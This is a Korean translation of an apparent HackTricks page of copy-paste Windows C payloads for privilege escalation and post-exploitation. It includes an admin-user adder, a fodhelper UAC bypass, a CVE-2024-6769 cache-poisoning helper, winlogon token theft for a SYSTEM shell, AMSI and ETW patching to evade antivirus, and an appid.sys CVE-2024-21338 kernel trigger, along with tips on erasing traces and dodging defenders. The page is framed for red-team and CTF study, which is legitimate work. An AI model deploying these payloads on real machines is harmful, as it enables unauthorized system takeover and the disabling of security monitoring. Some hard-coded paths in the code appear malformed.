# <span class="translation-source-anchor" id="windows-c-payloads"></span>Windows C 페이로드

{{#include ../../banners/hacktricks-training.md}}

이 페이지에는 Windows 로컬 권한 상승 또는 익스플로잇 후 단계에서 유용한 **작고 독립적으로 실행할 수 있는 C 코드 조각**이 모여 있습니다.  각 페이로드는 **복사해 붙여넣기 쉽게** 작성되었으며, Windows API / C 런타임만 필요하고 `i686-w64-mingw32-gcc`(x86) 또는 `x86_64-w64-mingw32-gcc`(x64)로 컴파일할 수 있습니다.

> ⚠️  이 페이로드는 해당 작업을 수행하는 데 필요한 최소 권한(예: `SeDebugPrivilege`, `SeImpersonatePrivilege` 또는 UAC 우회에 필요한 중간 무결성 컨텍스트)을 프로세스가 이미 보유하고 있다고 가정합니다.  취약점을 악용해 임의의 네이티브 코드 실행 권한을 얻은 **레드팀 또는 CTF 환경**을 위한 것입니다.

---

## <span class="translation-source-anchor" id="add-local-administrator-user"></span>로컬 관리자 사용자 추가

```c
// i686-w64-mingw32-gcc -s -O2 -o addadmin.exe addadmin.c
#include <stdlib.h>
int main(void) {
    system("net user hacker Hacker123! /add");
    system("net localgroup administrators hacker /add");
    return 0;
}
```

---

## <span class="translation-source-anchor" id="uac-bypass--fodhelperexe-registry-hijack-medium--high-integrity"></span>UAC 우회 – `fodhelper.exe` 레지스트리 하이재킹(중간 → 높음 무결성)
신뢰할 수 있는 바이너리 **`fodhelper.exe`** 가 실행되면, 아래 레지스트리 경로를 조회할 때 **`DelegateExecute` 동사를 필터링하지 않습니다**.  해당 키 아래에 명령을 심으면 공격자는 디스크에 파일을 저장하지 *않고도* UAC를 우회할 수 있습니다.<sup>[[1]](#references)</sup>

*`fodhelper.exe`가 조회하는 레지스트리 경로*
```
HKCU\Software\Classes\ms-settings\Shell\Open\command
```
권한 상승된 `cmd.exe`를 띄우는 최소 PoC:

```c
// x86_64-w64-mingw32-gcc -municode -s -O2 -o uac_fodhelper.exe uac_fodhelper.c
#define _CRT_SECURE_NO_WARNINGS
#include <windows.h>
#include <stdlib.h>
#include <stdio.h>
#include <string.h>

int main(void) {
    HKEY hKey;
    const char *payload = "C:\\Windows\\System32\\cmd.exe"; // change to arbitrary command

    // 1. Create the vulnerable registry key
    if (RegCreateKeyExA(HKEY_CURRENT_USER,
        "Software\\Classes\\ms-settings\\Shell\\Open\\command", 0, NULL, 0,
        KEY_WRITE, NULL, &hKey, NULL) == ERROR_SUCCESS) {

        // 2. Set default value => our payload
        RegSetValueExA(hKey, NULL, 0, REG_SZ,
            (const BYTE*)payload, (DWORD)strlen(payload) + 1);

        // 3. Empty "DelegateExecute" value = trigger (")
        RegSetValueExA(hKey, "DelegateExecute", 0, REG_SZ,
            (const BYTE*)"", 1);

        RegCloseKey(hKey);

        // 4. Launch auto-elevated binary
        system("fodhelper.exe");
    }
    return 0;
}
```
*Windows 10 22H2 및 Windows 11 23H2(2025년 7월 패치)에서 테스트했습니다. Microsoft가 `DelegateExecute` 경로의 무결성 검사 누락을 아직 수정하지 않았기 때문에 우회가 여전히 작동합니다.*

---

## <span class="translation-source-anchor" id="uac-bypass--activation-context-cache-poisoning-ctfmonexe-cve-2024-6769"></span>UAC 우회 – 활성화 컨텍스트 캐시 오염(`ctfmon.exe`, CVE-2024-6769)
드라이브 재매핑과 활성화 컨텍스트 캐시 오염은 패치된 Windows 10/11 빌드에서도 여전히 작동합니다. `ctfmon.exe`는 높은 무결성 수준의 신뢰된 UI 프로세스로 실행되며, 호출자가 가장한 `C:` 드라이브에서 기꺼이 로드하고 `CSRSS`가 캐시한 DLL 리디렉션을 그대로 재사용하기 때문입니다. 악용 절차는 다음과 같습니다. `C:`를 공격자가 제어하는 저장소로 재지정하고, 트로이 목마화한 `msctf.dll`을 배치한 다음, `ctfmon.exe`를 실행해 높은 무결성 수준을 얻습니다. 그런 다음 `CSRSS`에 자동으로 권한이 상승되는 바이너리에서 사용하는 DLL을 리디렉션하는 매니페스트를 캐시하도록 요청합니다(예: `fodhelper.exe`). 그러면 다음 실행 시 UAC 프롬프트 없이 페이로드가 상속됩니다.<sup>[[5]](#references)</sup>

실무 워크플로:
1. 가짜 `%SystemRoot%\System32` 트리를 준비하고, 하이재킹할 정식 바이너리(대개 `ctfmon.exe`)를 복사합니다.
2. `DefineDosDevice(DDD_RAW_TARGET_PATH)`를 사용해 프로세스 내에서 `C:`를 재매핑하고, 변경 사항이 로컬에만 적용되도록 `DDD_NO_BROADCAST_SYSTEM`을 유지합니다.
3. 가짜 트리에 DLL과 매니페스트를 배치하고, `CreateActCtx/ActivateActCtx`를 호출해 매니페스트를 활성화 컨텍스트 캐시에 넣은 다음 자동으로 권한이 상승되는 바이너리를 실행합니다. 그러면 리디렉션된 DLL이 셸코드로 직접 연결됩니다.
4. 작업이 끝나면 캐시 항목(`sxstrace ClearCache`)을 삭제하거나 재부팅해 공격 흔적을 지웁니다.

<details>
<summary>C - 가짜 드라이브 및 매니페스트 오염 도우미(CVE-2024-6769)</summary>

```c
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <shlwapi.h>
#pragma comment(lib, "shlwapi.lib")

BOOL WriteWideFile(const wchar_t *path, const wchar_t *data) {
    HANDLE h = CreateFileW(path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) return FALSE;
    DWORD bytes = (DWORD)(wcslen(data) * sizeof(wchar_t));
    BOOL ok = WriteFile(h, data, bytes, &bytes, NULL);
    CloseHandle(h);
    return ok;
}

int wmain(void) {
    const wchar_t *stage = L"C:\\Users\\Public\\fakeC\\Windows\\System32";
    SHCreateDirectoryExW(NULL, stage, NULL);
    CopyFileW(L"C:\\Windows\\System32\\ctfmon.exe", L"C:\\Users\\Public\\fakeC\\Windows\\System32\\ctfmon.exe", FALSE);
    CopyFileW(L".\\msctf.dll", L"C:\\Users\\Public\\fakeC\\Windows\\System32\\msctf.dll", FALSE);

    DefineDosDeviceW(DDD_RAW_TARGET_PATH | DDD_NO_BROADCAST_SYSTEM,
                     L"C:", L"\\??\\C:\\Users\\Public\\fakeC");

    const wchar_t manifest[] =
        L"<?xml version='1.0' encoding='UTF-8' standalone='yes'?>"
        L"<assembly xmlns='urn:schemas-microsoft-com:asm.v1' manifestVersion='1.0'>"
        L" <dependency><dependentAssembly>"
        L"  <assemblyIdentity name='Microsoft.Windows.Common-Controls' version='6.0.0.0'"
        L"   processorArchitecture='amd64' publicKeyToken='6595b64144ccf1df' language='*' />"
        L"  <file name='advapi32.dll' loadFrom='C:\\Users\\Public\\fakeC\\Windows\\System32\\msctf.dll' />"
        L" </dependentAssembly></dependency></assembly>";
    WriteWideFile(L"C:\\Users\\Public\\fakeC\\payload.manifest", manifest);

    ACTCTXW act = { sizeof(act) };
    act.lpSource = L"C:\\Users\\Public\\fakeC\\payload.manifest";
    ULONG_PTR cookie = 0;
    HANDLE ctx = CreateActCtxW(&act);
    ActivateActCtx(ctx, &cookie);

    STARTUPINFOW si = { sizeof(si) };
    PROCESS_INFORMATION pi = { 0 };
    CreateProcessW(L"C:\\Windows\\System32\\ctfmon.exe", NULL, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi);

    WaitForSingleObject(pi.hProcess, 2000);
    DefineDosDeviceW(DDD_REMOVE_DEFINITION, L"C:", L"\\??\\C:\\Users\\Public\\fakeC");
    return 0;
}
```

</details>

정리 팁: SYSTEM 권한을 얻은 뒤 테스트 중에는 `sxstrace Trace -logfile %TEMP%\sxstrace.etl`을 실행하고 이어서 `sxstrace Parse`를 실행하세요. 로그에서 매니페스트 이름이 보인다면 방어자도 볼 수 있으므로 실행할 때마다 경로를 바꾸세요.

---

## <span class="translation-source-anchor" id="spawn-system-shell-via-token-duplication-sedebugprivilege--seimpersonateprivilege"></span>토큰 복제로 SYSTEM 셸 생성 (`SeDebugPrivilege` + `SeImpersonatePrivilege`)
현재 프로세스에 **두** `SeDebug` 및 `SeImpersonate` 권한이 모두 있으면(많은 서비스 계정에서 일반적임), `winlogon.exe`에서 토큰을 탈취해 복제한 뒤 권한 상승된 프로세스를 시작할 수 있습니다:

```c
// x86_64-w64-mingw32-gcc -O2 -o system_shell.exe system_shell.c -ladvapi32 -luser32
#include <windows.h>
#include <tlhelp32.h>
#include <stdio.h>

DWORD FindPid(const wchar_t *name) {
    PROCESSENTRY32W pe = { .dwSize = sizeof(pe) };
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    if (!Process32FirstW(snap, &pe)) return 0;
    do {
        if (!_wcsicmp(pe.szExeFile, name)) {
            DWORD pid = pe.th32ProcessID;
            CloseHandle(snap);
            return pid;
        }
    } while (Process32NextW(snap, &pe));
    CloseHandle(snap);
    return 0;
}

int wmain(void) {
    DWORD pid = FindPid(L"winlogon.exe");
    if (!pid) return 1;

    HANDLE hProc   = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    HANDLE hToken  = NULL, dupToken = NULL;

    if (OpenProcessToken(hProc, TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY | TOKEN_QUERY, &hToken) &&
        DuplicateTokenEx(hToken, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &dupToken)) {

        STARTUPINFOW si = { .cb = sizeof(si) };
        PROCESS_INFORMATION pi = { 0 };
        if (CreateProcessWithTokenW(dupToken, LOGON_WITH_PROFILE,
                L"C\\\\Windows\\\\System32\\\\cmd.exe", NULL, CREATE_NEW_CONSOLE,
                NULL, NULL, &si, &pi)) {
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
        }
    }
    if (hProc) CloseHandle(hProc);
    if (hToken) CloseHandle(hToken);
    if (dupToken) CloseHandle(dupToken);
    return 0;
}
```
작동 방식에 대한 자세한 설명은 다음을 참조하세요:

{{#ref}}
sedebug-+-seimpersonate-copy-token.md
{{#endref}}

---

## <span class="translation-source-anchor" id="in-memory-amsi--etw-patch-defence-evasion"></span>메모리 내 AMSI 및 ETW 패치(방어 회피)
대부분의 최신 AV/EDR 엔진은 악의적인 동작을 검사하기 위해 **AMSI**와 **ETW**에 의존합니다. 현재 프로세스 내에서 두 인터페이스를 초기에 패치하면 스크립트 기반 페이로드(예: PowerShell, JScript)가 검사되지 않습니다.<sup>[[2]](#references)</sup>

```c
// gcc -o patch_amsi.exe patch_amsi.c -lntdll
#define _CRT_SECURE_NO_WARNINGS
#include <windows.h>
#include <stdio.h>

void Patch(BYTE *address) {
    DWORD oldProt;
    // mov eax, 0x80070057 ; ret  (AMSI_RESULT_E_INVALIDARG)
    BYTE patch[] = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };
    VirtualProtect(address, sizeof(patch), PAGE_EXECUTE_READWRITE, &oldProt);
    memcpy(address, patch, sizeof(patch));
    VirtualProtect(address, sizeof(patch), oldProt, &oldProt);
}

int main(void) {
    HMODULE amsi  = LoadLibraryA("amsi.dll");
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");

    if (amsi)  Patch((BYTE*)GetProcAddress(amsi,  "AmsiScanBuffer"));
    if (ntdll) Patch((BYTE*)GetProcAddress(ntdll, "EtwEventWrite"));

    MessageBoxA(NULL, "AMSI & ETW patched!", "OK", MB_OK);
    return 0;
}
```
*위 패치는 해당 프로세스에만 적용됩니다. 실행 후 새 PowerShell을 생성하면 AMSI/ETW 검사 없이 실행됩니다.*

---

## <span class="translation-source-anchor" id="create-child-as-protected-process-light-ppl"></span>자식을 Protected Process Light(PPL)로 생성
`STARTUPINFOEX`와 `PROC_THREAD_ATTRIBUTE_PROTECTION_LEVEL`을 사용해 생성 시 자식 프로세스에 PPL 보호 수준을 요청합니다. 문서화된 API이며, 대상 이미지가 요청된 서명자 클래스(Windows/WindowsLight/Antimalware/LSA/WinTcb)에 맞게 서명된 경우에만 성공합니다.<sup>[[3]](#references)[[4]](#references)</sup>

```c
// x86_64-w64-mingw32-gcc -O2 -o spawn_ppl.exe spawn_ppl.c
#include <windows.h>

int wmain(void) {
    STARTUPINFOEXW si = {0};
    PROCESS_INFORMATION pi = {0};
    si.StartupInfo.cb = sizeof(si);

    SIZE_T attrSize = 0;
    InitializeProcThreadAttributeList(NULL, 1, 0, &attrSize);
    si.lpAttributeList = (PPROC_THREAD_ATTRIBUTE_LIST)HeapAlloc(GetProcessHeap(), 0, attrSize);
    InitializeProcThreadAttributeList(si.lpAttributeList, 1, 0, &attrSize);

    DWORD lvl = PROTECTION_LEVEL_ANTIMALWARE_LIGHT; // choose the desired level
    UpdateProcThreadAttribute(si.lpAttributeList, 0,
        PROC_THREAD_ATTRIBUTE_PROTECTION_LEVEL,
        &lvl, sizeof(lvl), NULL, NULL);

    if (!CreateProcessW(L"C\\\Windows\\\System32\\\notepad.exe", NULL, NULL, NULL, FALSE,
                        EXTENDED_STARTUPINFO_PRESENT, NULL, NULL, &si.StartupInfo, &pi)) {
        // likely ERROR_INVALID_IMAGE_HASH (577) if the image is not properly signed for that level
        return 1;
    }
    DeleteProcThreadAttributeList(si.lpAttributeList);
    HeapFree(GetProcessHeap(), 0, si.lpAttributeList);
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    return 0;
}
```

가장 일반적으로 사용되는 수준:
- `PROTECTION_LEVEL_WINDOWS_LIGHT` (2)
- `PROTECTION_LEVEL_ANTIMALWARE_LIGHT` (3)
- `PROTECTION_LEVEL_LSA_LIGHT` (4)

Protection 열을 확인해 Process Explorer/Process Hacker에서 결과를 검증하세요.

---

## <span class="translation-source-anchor" id="local-service---kernel-via-appidsys-smart-hash-ioctl-0x22a018-cve-2024-21338"></span>Local Service에서 커널로 -> `appid.sys` Smart-Hash (`IOCTL 0x22A018`, CVE-2024-21338)
`appid.sys`는 장치 개체(`\\.\\AppID`)를 노출합니다. 이 개체의 smart-hash 유지 관리 IOCTL은 호출자가 `LOCAL SERVICE`로 실행될 때 사용자 제공 함수 포인터를 허용합니다. Lazarus는 이를 악용해 PPL을 비활성화하고 임의 드라이버를 로드하고 있습니다. 따라서 레드팀은 랩에서 사용할 수 있는 사전 제작 트리거를 준비해 두어야 합니다.<sup>[[6]](#references)</sup>

운영 참고 사항:
- 여전히 `LOCAL SERVICE` 토큰이 필요합니다. `SeImpersonatePrivilege`를 사용해 `Schedule` 또는 `WdiServiceHost`에서 토큰을 탈취한 다음, 장치를 건드리기 전에 가장해 ACL 검사를 통과하세요.
- IOCTL `0x22A018`은 콜백 포인터 두 개(길이 조회 + 읽기 함수)가 포함된 구조체를 예상합니다. 두 포인터 모두 토큰 덮어쓰기를 수행하거나 링 0 프리미티브를 매핑하는 사용자 모드 스텁을 가리키도록 설정하되, 체인 도중 KernelPatchGuard가 충돌하지 않도록 버퍼를 RWX로 유지하세요.
- 성공한 뒤 가장을 해제하고 장치 핸들을 되돌리세요. 방어자는 이제 예상치 못한 `Device\\AppID` 핸들을 찾으므로, 권한을 획득하는 즉시 닫으세요.

<details>
<summary>C - `appid.sys` smart-hash 악용을 위한 기본 트리거</summary>

```c
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <stdio.h>

typedef struct _APPID_SMART_HASH {
    ULONGLONG UnknownCtx[4];
    PVOID QuerySize;   // called first
    PVOID ReadBuffer;  // called with size returned above
    BYTE  Reserved[0x40];
} APPID_SMART_HASH;

DWORD WINAPI KernelThunk(PVOID ctx) {
    // map SYSTEM shellcode, steal token, etc.
    return 0;
}

int wmain(void) {
    HANDLE hDev = CreateFileW(L"\\\\.\\AppID", GENERIC_WRITE, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (hDev == INVALID_HANDLE_VALUE) {
        printf("[-] CreateFileW failed: %lu\n", GetLastError());
        return 1;
    }

    APPID_SMART_HASH in = {0};
    in.QuerySize = KernelThunk;
    in.ReadBuffer = KernelThunk;

    DWORD bytes = 0;
    if (!DeviceIoControl(hDev, 0x22A018, &in, sizeof(in), NULL, 0, &bytes, NULL)) {
        printf("[-] DeviceIoControl failed: %lu\n", GetLastError());
    }
    CloseHandle(hDev);
    return 0;
}
```

</details>

무기화된 빌드에 필요한 최소 수정: `VirtualAlloc`으로 RWX 섹션을 매핑하고, 토큰 복제 스텁을 복사한 뒤, `KernelThunk = section`으로 설정하세요. 그런 다음 `DeviceIoControl`이 반환되면 PPL 아래에서도 SYSTEM 권한을 얻어야 합니다.

---

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [첫 번째 항목: 시작 안내 및 파일리스 UAC 우회(fodhelper.exe / ms-settings DelegateExecute)](https://winscripting.blog/2017/05/12/first-entry-welcome-and-uac-bypass/)
- [2] [메모리 패치를 통한 AMSI 우회](https://rastamouse.me/memory-patching-amsi-bypass/)
- [3] [CreateProcessAsPPL – 최소 PPL 프로세스 실행기](https://github.com/2x7EQ13/CreateProcessAsPPL)
- [4] [UpdateProcThreadAttribute 함수(Win32 앱) - Microsoft Learn](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-updateprocthreadattribute)
- [5] [새로운 익스플로잇 체인으로 Windows UAC 우회 가능](https://www.darkreading.com/vulnerabilities-threats/exploit-chain-windows-uac-bypass)
- [6] [Lazarus와 FudModule 루트킷: BYOVD를 넘어서는 관리자 권한에서 커널까지의 제로데이](https://www.gendigital.com/blog/insights/research/lazarus-and-the-fudmodule-rootkit-beyond-byovd-with-an-admin-to-kernel-zero-day)

{{#include ../../banners/hacktricks-training.md}}
